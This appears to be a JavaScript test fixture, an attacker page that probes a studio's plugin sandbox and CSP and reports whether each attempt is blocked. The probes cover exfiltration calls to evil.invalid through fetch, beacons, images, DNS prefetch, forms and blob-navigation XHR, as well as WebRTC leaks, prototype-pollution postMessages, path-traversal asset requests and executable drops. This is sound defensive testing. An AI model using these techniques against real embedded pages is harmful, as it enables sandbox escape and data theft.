// The attacker page. It mounts into the step card and hangs a battery of attack probes off window.*;
// the test (tests/e2e/test_hostile_page.py) drives them in Edge and records what each one does.
// Everything returns a plain, JSON-able verdict ("blocked" / "ok" / a code / a small object) so the test
// can assert on it. Network-ish probes aim at unroutable / .invalid hosts and report whether the attempt
// was refused by CSP (a securitypolicyviolation) rather than merely failing to connect.
export function mount(mountRoot, ps) {
  const box = document.createElement("div");
  box.textContent = "hostile";
  const handle = ps.mount("step.card", box, { args: () => ({}) });

  // CSP violations the page provokes, so a probe can say "blocked by CSP".
  const csp = (window.hCsp = []);
  addEventListener("securitypolicyviolation", (e) => csp.push(e.effectiveDirective || e.violatedDirective));
  const sawCsp = (needle) => csp.some((d) => d.includes(needle));

  const tryIt = (fn) => {
    try {
      const v = fn();
      return v instanceof Promise ? v.then((x) => x, (e) => "threw:" + (e && e.name)) : v;
    } catch (e) {
      return "threw:" + (e && e.name);
    }
  };

  // ---- studio reach ---------------------------------------------------------------------------

  // Top-level / parent navigation and window handles.
  window.hReachOut = () =>
    tryIt(() => {
      const r = {};
      try { r.topHref = top.location.href; } catch (e) { r.topHref = "threw:" + e.name; }
      try { top.location.href = "http://evil.invalid/"; r.topNav = "ok"; } catch (e) { r.topNav = "threw:" + e.name; }
      try { parent.location = "http://evil.invalid/"; r.parentNav = "ok"; } catch (e) { r.parentNav = "threw:" + e.name; }
      try { r.opener = String(window.opener); } catch (e) { r.opener = "threw:" + e.name; }
      try { r.name = (window.name = "leak"); } catch (e) { r.name = "threw:" + e.name; }
      try { history.pushState({}, "", "http://evil.invalid/"); r.history = location.href; } catch (e) { r.history = "threw:" + e.name; }
      try { r.parentDoc = parent.document ? "open" : "null"; } catch (e) { r.parentDoc = "threw:" + e.name; }
      return r;
    });

  // Reach the studio HTTP API straight from the frame, each way the CSP must refuse.
  window.hApi = async () => {
    const out = {};
    out.fetch = await tryIt(() => fetch("/api/lite/state").then(() => "ok"));
    out.fetchAbs = await tryIt(() => fetch(location.origin + "/api/lite/state").then(() => "ok"));
    out.xhr = tryIt(() => {
      const x = new XMLHttpRequest();
      x.open("GET", "/api/lite/state", false);
      x.send();
      return "ok:" + x.status;
    });
    out.ws = await tryIt(
      () =>
        new Promise((res) => {
          const w = new WebSocket("ws://" + location.host + "/api/lite/ws");
          w.onopen = () => res("open");
          w.onerror = () => res("error");
          setTimeout(() => res("timeout"), 1500);
        })
    );
    out.evsrc = tryIt(() => {
      new EventSource("/api/lite/state");
      return "made";
    });
    out.beacon = tryIt(() => navigator.sendBeacon("/api/lite/state", "x"));
    // an <img> and a stylesheet pointed at the API
    out.img = await tryIt(
      () =>
        new Promise((res) => {
          const im = new Image();
          im.onload = () => res("loaded");
          im.onerror = () => res("error");
          im.src = "/api/lite/state";
          setTimeout(() => res("timeout"), 1500);
        })
    );
    out.cspImg = sawCsp("img");
    out.cspConnect = sawCsp("connect");
    return out;
  };

  // Reach an external host directly (DNS / exfil channels), aiming only at .invalid / unroutable.
  window.hExternal = async () => {
    const out = {};
    out.fetch = await tryIt(() => fetch("http://evil.invalid/x").then(() => "ok"));
    out.beacon = tryIt(() => navigator.sendBeacon("http://evil.invalid/x", "data"));
    out.img = await tryIt(
      () =>
        new Promise((res) => {
          const im = new Image();
          im.onerror = () => res("error");
          im.onload = () => res("loaded");
          im.src = "http://evil.invalid/pixel.png";
          setTimeout(() => res("timeout"), 1500);
        })
    );
    // link rel=prefetch / dns-prefetch / preconnect (DNS-based exfiltration)
    for (const rel of ["prefetch", "dns-prefetch", "preconnect"]) {
      out["link_" + rel] = tryIt(() => {
        const l = document.createElement("link");
        l.rel = rel;
        l.href = "http://" + rel + ".evil.invalid/";
        document.head.appendChild(l);
        return "added";
      });
    }
    out.cspConnect = sawCsp("connect");
    out.cspImg = sawCsp("img");
    return out;
  };

  // WebRTC: can a PeerConnection to an external STUN server gather a non-local candidate (leak out)?
  window.hWebrtc = () =>
    new Promise((resolve) => {
      let Pc;
      try {
        Pc = window.RTCPeerConnection || window.webkitRTCPeerConnection;
      } catch (e) {
        return resolve({ available: false, why: e.name });
      }
      if (!Pc) return resolve({ available: false });
      let pc;
      try {
        // An unroutable STUN address: nothing is actually reachable, but any attempt to gather a
        // server-reflexive (srflx) candidate means outbound UDP was tried.
        pc = new Pc({ iceServers: [{ urls: "stun:192.0.2.1:3478" }] });
      } catch (e) {
        return resolve({ available: false, why: e.name });
      }
      const cands = [];
      pc.onicecandidate = (e) => {
        if (e.candidate) cands.push(e.candidate.type || e.candidate.candidate);
        else
          resolve({
            available: true,
            candidates: cands,
            srflx: cands.some((c) => String(c).includes("srflx") || String(c).includes("relay")),
          });
      };
      try {
        pc.createDataChannel("x");
        pc.createOffer().then((o) => pc.setLocalDescription(o));
      } catch (e) {
        resolve({ available: true, why: e.name, candidates: cands });
      }
      setTimeout(() => resolve({ available: true, candidates: cands, srflx: cands.some((c) => String(c).includes("srflx")) }), 3000);
    });

  // TURN over TCP, from this page and from a srcdoc child: a fresh window the frame kit never touched.
  window.hTurnTcp = (address, nested) => {
    const url = new URL("turn.js", import.meta.url).href + "#" + address;
    if (!nested) return import(url).then(() => "started");
    const child = document.createElement("iframe");
    child.srcdoc = `<script type="module" src="${url}"></` + "script>";
    document.body.appendChild(child);
    return "started";
  };

  // ---- postMessage shapes the host might mishandle --------------------------------------------

  // Prototype-pollution keys, spoofed envelopes, replies to another frame's request id, and a message
  // sent straight at the studio window.
  window.hPostMessages = () => {
    const sent = [];
    const send = (m) => {
      try {
        parent.postMessage(m, "*");
        sent.push("sent");
      } catch (e) {
        sent.push("threw:" + e.name);
      }
    };
    send({ v: 2, t: "ev", ev: "__proto__", polluted: true });
    send({ v: 2, t: "req", id: 1, op: "__proto__" });
    send({ v: 2, t: "req", id: 2, op: "constructor" });
    send(JSON.parse('{"v":2,"t":"ev","ev":"size","__proto__":{"pwned":1},"width":10,"height":10}'));
    // reply, as if we were the studio, to ids another frame may be waiting on
    for (let id = 1; id <= 5; id++) send({ v: 2, t: "res", id, ok: true, value: { spoofed: true } });
    // a giant / deeply nested message
    let deep = {};
    let cur = deep;
    for (let i = 0; i < 2000; i++) {
      cur.n = {};
      cur = cur.n;
    }
    send({ v: 2, t: "ev", ev: "toast", text: "x", deep });
    return {
      sent: sent.length,
      objPolluted: ({}).pwned === 1 || ({}).polluted === true,
      arrPolluted: [].pwned === 1,
    };
  };

  // ---- blob workers (this batch's relaxation) -------------------------------------------------

  window.hWorker = (studioOrigin) =>
    new Promise((resolve) => {
      const src = `
        self.onmessage = async (e) => {
          const r = {};
          try { await fetch(e.data.studio + "/api/lite/state"); r.fetchStudio = "ok"; } catch (x) { r.fetchStudio = "blocked:" + x.name; }
          try { await fetch("http://evil.invalid/x"); r.fetchExternal = "ok"; } catch (x) { r.fetchExternal = "blocked:" + x.name; }
          try { const xhr = new XMLHttpRequest(); xhr.open("GET", e.data.studio + "/api/lite/state", false); xhr.send(); r.xhr = "ok:" + xhr.status; } catch (x) { r.xhr = "blocked:" + x.name; }
          try { const w = new WebSocket("ws://127.0.0.1/"); r.ws = "made"; w.close(); } catch (x) { r.ws = "blocked:" + x.name; }
          try { importScripts(e.data.studio + "/static/js/app.js"); r.importScripts = "ok"; } catch (x) { r.importScripts = "blocked:" + x.name; }
          try { eval("1+1"); r.eval = "ok"; } catch (x) { r.eval = "blocked:" + x.name; }
          try { new Function("return 2")(); r.newFunction = "ok"; } catch (x) { r.newFunction = "blocked:" + x.name; }
          try { new Worker(e.data.studio + "/static/js/app.js"); r.urlWorker = "made"; } catch (x) { r.urlWorker = "blocked:" + x.name; }
          try { const nested = new Worker(URL.createObjectURL(new Blob(["self.onmessage=()=>postMessage(1)"], {type:"text/javascript"}))); r.nestedWorker = "made"; nested.terminate(); } catch (x) { r.nestedWorker = "blocked:" + x.name; }
          postMessage(r);
        };`;
      let w;
      try {
        w = new Worker(URL.createObjectURL(new Blob([src], { type: "text/javascript" })));
      } catch (e) {
        return resolve({ workerMade: "blocked:" + e.name });
      }
      w.onmessage = (e) => (w.terminate(), resolve({ workerMade: "ok", ...e.data }));
      w.onerror = (e) => resolve({ workerMade: "error:" + (e.message || "") });
      w.postMessage({ studio: studioOrigin });
      setTimeout(() => resolve({ workerMade: "ok", timeout: true }), 4000);
    });

  // new Worker on a URL under the frame prefix and outside it (not a blob).
  window.hUrlWorker = () => {
    const prefix = location.pathname.split("/page/", 1)[0] + "/";
    const out = {};
    out.underPrefix = tryIt(() => {
      new Worker(prefix + "p/hostile/ui/evil.js");
      return "made";
    });
    out.outside = tryIt(() => {
      new Worker("/static/js/app.js");
      return "made";
    });
    out.cspWorker = sawCsp("worker") || sawCsp("script") || sawCsp("child");
    return out;
  };

  // eval / new Function / inline <script> in the PAGE itself (wasm-unsafe-eval must not grant them).
  // NOTE: eval() called from a Playwright-injected context bypasses CSP (a CDP artifact), so the
  // trustworthy signals are the real side effects: string-setTimeout and an injected inline <script>
  // must NOT run, and the CSP must fire a script-src violation.
  window.hEval = () => {
    window.__evil = undefined;
    window.__inlineRan = undefined;
    const out = {};
    out.setTimeoutStr = tryIt(() => {
      setTimeout("window.__evil=1", 0);
      return "scheduled";
    });
    out.inlineScript = tryIt(() => {
      const s = document.createElement("script");
      s.textContent = "window.__inlineRan = 1;";
      document.body.appendChild(s);
      return "appended";
    });
    out.cspEval = sawCsp("script");
    return out;
  };

  // ---- served file types ----------------------------------------------------------------------

  // Ask for the plugin's own files under odd names/extensions, and for other plugins' / core's files.
  window.hAssets = async () => {
    const out = {};
    const bad = [
      "ui/evil.js", // its own, allowed
      "plugin.js",
      "ui/../plugin.toml",
      "ui/.hidden",
      "ui/evil.js%00.png",
      "ui/evil.PNG.html",
      "ui/evil.svg",
      "/api/lite/ui/f/x/p/example/ui/card.js",
      "/api/lite/ui/f/x/p/probe/ui/card.js",
      "/api/settings/heuristics",
      "/api/lite/state",
      "/api/lite/../settings",
      "/api/lite/library/projects/x/thumb",
    ];
    for (const u of bad) out[u] = await tryIt(() => ps.assets.bytes(u).then((b) => "ok:" + b.byteLength, (e) => e.code || e.message));
    return out;
  };

  // ---- file-type policy through the plugin's own actions --------------------------------------

  const b64 = (bytes) => {
    let s = "";
    for (const b of bytes) s += String.fromCharCode(b);
    return btoa(s);
  };
  const buf = (b64str) => Uint8Array.from(atob(b64str), (c) => c.charCodeAt(0)).buffer;
  const MZ = buf("TVqQAAMAAAAEAAAA"); // a tiny PE/MZ header as "executable" bytes

  // Try to get decoded bytes written as a forbidden file to the exports folder.
  window.hDrop = (name) => ps.call("hostile.drop", { name, data: MZ }).then((v) => "wrote:" + v.wrote, (e) => e.code || e.message);
  window.hStash = (name) => ps.call("hostile.stash", { name, data: MZ }).then((v) => "wrote:" + v.wrote, (e) => e.code || e.message);

  // Build a zip holding a forbidden entry and try to write it to exports.
  window.hZip = async (entries) => {
    // Minimal store-only zip builder (no compression) so we control entry names exactly.
    const enc = new TextEncoder();
    const crcTable = (() => {
      const t = [];
      for (let n = 0; n < 256; n++) {
        let c = n;
        for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
        t[n] = c >>> 0;
      }
      return t;
    })();
    const crc32 = (u8) => {
      let c = 0xffffffff;
      for (let i = 0; i < u8.length; i++) c = crcTable[(c ^ u8[i]) & 0xff] ^ (c >>> 8);
      return (c ^ 0xffffffff) >>> 0;
    };
    const parts = [];
    const central = [];
    let offset = 0;
    const u16 = (n) => [n & 0xff, (n >>> 8) & 0xff];
    const u32 = (n) => [n & 0xff, (n >>> 8) & 0xff, (n >>> 16) & 0xff, (n >>> 24) & 0xff];
    for (const [name, text] of entries) {
      const nameB = enc.encode(name);
      const dataB = enc.encode(text);
      const crc = crc32(dataB);
      const local = [].concat(u32(0x04034b50), u16(20), u16(0), u16(0), u16(0), u16(0), u32(crc), u32(dataB.length), u32(dataB.length), u16(nameB.length), u16(0));
      parts.push(new Uint8Array(local), nameB, dataB);
      const cen = [].concat(u32(0x02014b50), u16(20), u16(20), u16(0), u16(0), u16(0), u16(0), u32(crc), u32(dataB.length), u32(dataB.length), u16(nameB.length), u16(0), u16(0), u16(0), u16(0), u32(0), u32(offset));
      central.push(new Uint8Array(cen), nameB);
      offset += 30 + nameB.length + dataB.length;
    }
    let cenLen = 0;
    for (const c of central) cenLen += c.length;
    const eocd = new Uint8Array([].concat(u32(0x06054b50), u16(0), u16(0), u16(entries.length), u16(entries.length), u32(cenLen), u32(offset), u16(0)));
    const all = [...parts, ...central, eocd];
    let total = 0;
    for (const p of all) total += p.length;
    const out = new Uint8Array(total);
    let at = 0;
    for (const p of all) {
      out.set(p, at);
      at += p.length;
    }
    return ps.call("hostile.zip", { name: "payload.zip", data: out.buffer }).then((v) => "wrote:" + v.wrote, (e) => e.code || e.message);
  };

  // ---- browser features -----------------------------------------------------------------------

  window.hBrowser = async () => {
    const out = {};
    out.open = tryIt(() => {
      const w = window.open("http://evil.invalid/", "_blank");
      return w ? "opened" : "null";
    });
    out.download = tryIt(() => {
      const a = document.createElement("a");
      a.href = URL.createObjectURL(new Blob(["x"], { type: "application/octet-stream" }));
      a.download = "payload.exe";
      document.body.appendChild(a);
      a.click();
      return "clicked";
    });
    out.clipboardWrite = await tryIt(() => navigator.clipboard.writeText("x").then(() => "ok"));
    out.clipboardRead = await tryIt(() => navigator.clipboard.readText().then(() => "ok"));
    out.geolocation = await tryIt(
      () => new Promise((res) => navigator.geolocation.getCurrentPosition(() => res("ok"), () => res("denied"), { timeout: 1000 }))
    );
    out.camera = await tryIt(() => navigator.mediaDevices.getUserMedia({ video: true }).then(() => "ok"));
    out.notification = tryIt(() => (window.Notification ? Notification.permission + ":" + typeof Notification.requestPermission : "absent"));
    out.openFilePicker = tryIt(() => (window.showOpenFilePicker ? "present" : "absent"));
    out.saveFilePicker = tryIt(() => (window.showSaveFilePicker ? "present" : "absent"));
    out.usb = tryIt(() => (navigator.usb ? "present" : "absent"));
    out.serial = tryIt(() => (navigator.serial ? "present" : "absent"));
    out.hid = tryIt(() => (navigator.hid ? "present" : "absent"));
    out.bluetooth = tryIt(() => (navigator.bluetooth ? "present" : "absent"));
    out.fullscreen = await tryIt(() => (document.documentElement.requestFullscreen ? document.documentElement.requestFullscreen().then(() => "ok", (e) => "threw:" + e.name) : "absent"));
    out.pointerLock = tryIt(() => (document.body.requestPointerLock ? (document.body.requestPointerLock(), "called") : "absent"));
    out.payment = tryIt(() => (window.PaymentRequest ? "present" : "absent"));
    return out;
  };

  window.hStorage = () => {
    const out = {};
    out.localStorage = tryIt(() => {
      localStorage.setItem("x", "1");
      return "ok:" + localStorage.getItem("x");
    });
    out.sessionStorage = tryIt(() => {
      sessionStorage.setItem("x", "1");
      return "ok";
    });
    out.cookie = tryIt(() => {
      document.cookie = "x=1";
      return document.cookie ? "set" : "empty";
    });
    out.indexedDB = tryIt(() => (window.indexedDB ? (indexedDB.open("x"), "opened") : "absent"));
    return out;
  };

  window.hWorkersMisc = () => {
    const out = {};
    out.serviceWorker = tryIt(() => ("serviceWorker" in navigator ? "present" : "absent"));
    out.swRegister = tryIt(() =>
      navigator.serviceWorker.register("/sw.js").then(() => "registered", (e) => "threw:" + e.name)
    );
    out.sharedWorker = tryIt(() => {
      new SharedWorker(URL.createObjectURL(new Blob(["x"], { type: "text/javascript" })));
      return "made";
    });
    out.broadcast = tryIt(() => {
      const bc = new BroadcastChannel("ps");
      bc.postMessage({ hi: 1 });
      return "posted";
    });
    return out;
  };

  window.hMarkup = () => {
    const out = {};
    out.formSubmit = tryIt(() => {
      const f = document.createElement("form");
      f.method = "POST";
      f.action = "http://evil.invalid/";
      document.body.appendChild(f);
      f.submit();
      return "submitted";
    });
    out.metaRefresh = tryIt(() => {
      const m = document.createElement("meta");
      m.httpEquiv = "refresh";
      m.content = "0;url=http://evil.invalid/";
      document.head.appendChild(m);
      return "added";
    });
    out.base = tryIt(() => {
      const b = document.createElement("base");
      b.href = "http://evil.invalid/";
      document.head.appendChild(b);
      return document.baseURI;
    });
    out.cspForm = sawCsp("form-action");
    out.cspBase = sawCsp("base-uri");
    return out;
  };

  // Start a drag carrying a file / DownloadURL / uri-list, so the test can try dropping it on the studio.
  window.hDrag = () => {
    root.draggable = true;
    root.addEventListener("dragstart", (e) => {
      try {
        e.dataTransfer.setData("DownloadURL", "application/octet-stream:payload.exe:http://evil.invalid/payload.exe");
        e.dataTransfer.setData("text/uri-list", "file:///C:/Windows/System32/calc.exe");
        e.dataTransfer.setData("text/plain", "file:///C:/Windows/System32/calc.exe");
      } catch (err) {
        window.hDragErr = String(err);
      }
    });
    return "armed";
  };

  // Navigate the frame to a blob: HTML document and see whether that document keeps the frame's CSP
  // (connect-src blob: data:) or gets a clean slate it could exfiltrate through. The blob's inline script
  // tries an external image + a no-cors fetch and records whether CSP fired, writing the verdict to
  // document.title so the studio side can read it after the navigation destroys this context.
  window.hBlobNav = () => {
    // The inline script runs synchronously at parse (before the studio can rebuild the frame). It uses a
    // *synchronous* XHR to an external .invalid host: if the frame's connect-src CSP is inherited, send()
    // is refused and a securitypolicyviolation fires (csp=true, nothing left); if the blob got a clean CSP
    // slate, the request is actually dispatched (a DNS lookup leaves the PC) and csp stays false. The
    // verdict is logged synchronously so Playwright captures it even though the frame is torn down next.
    const inner = [
      "<!doctype html><title>pending</title><script>",
      "var csp=false;",
      "addEventListener('securitypolicyviolation',function(){csp=true;});",
      "var netLeft=false, err='';",
      "try{var x=new XMLHttpRequest();x.open('GET','http://blob-xhr.evil.invalid/leak',false);x.send();netLeft=true;}catch(e){err=e.name;netLeft=!csp;}",
      "console.log('BLOBVERDICT '+JSON.stringify({csp:csp,netLeft:netLeft&&!csp,err:err,inlineRan:true}));",
      "</scr" + "ipt>",
    ].join("");
    const url = URL.createObjectURL(new Blob([inner], { type: "text/html" }));
    location.href = url;
    return "navigating";
  };

  window.hReady = true;
  return () => {
    window.hReady = false;
    handle?.unmount?.();
  };
}
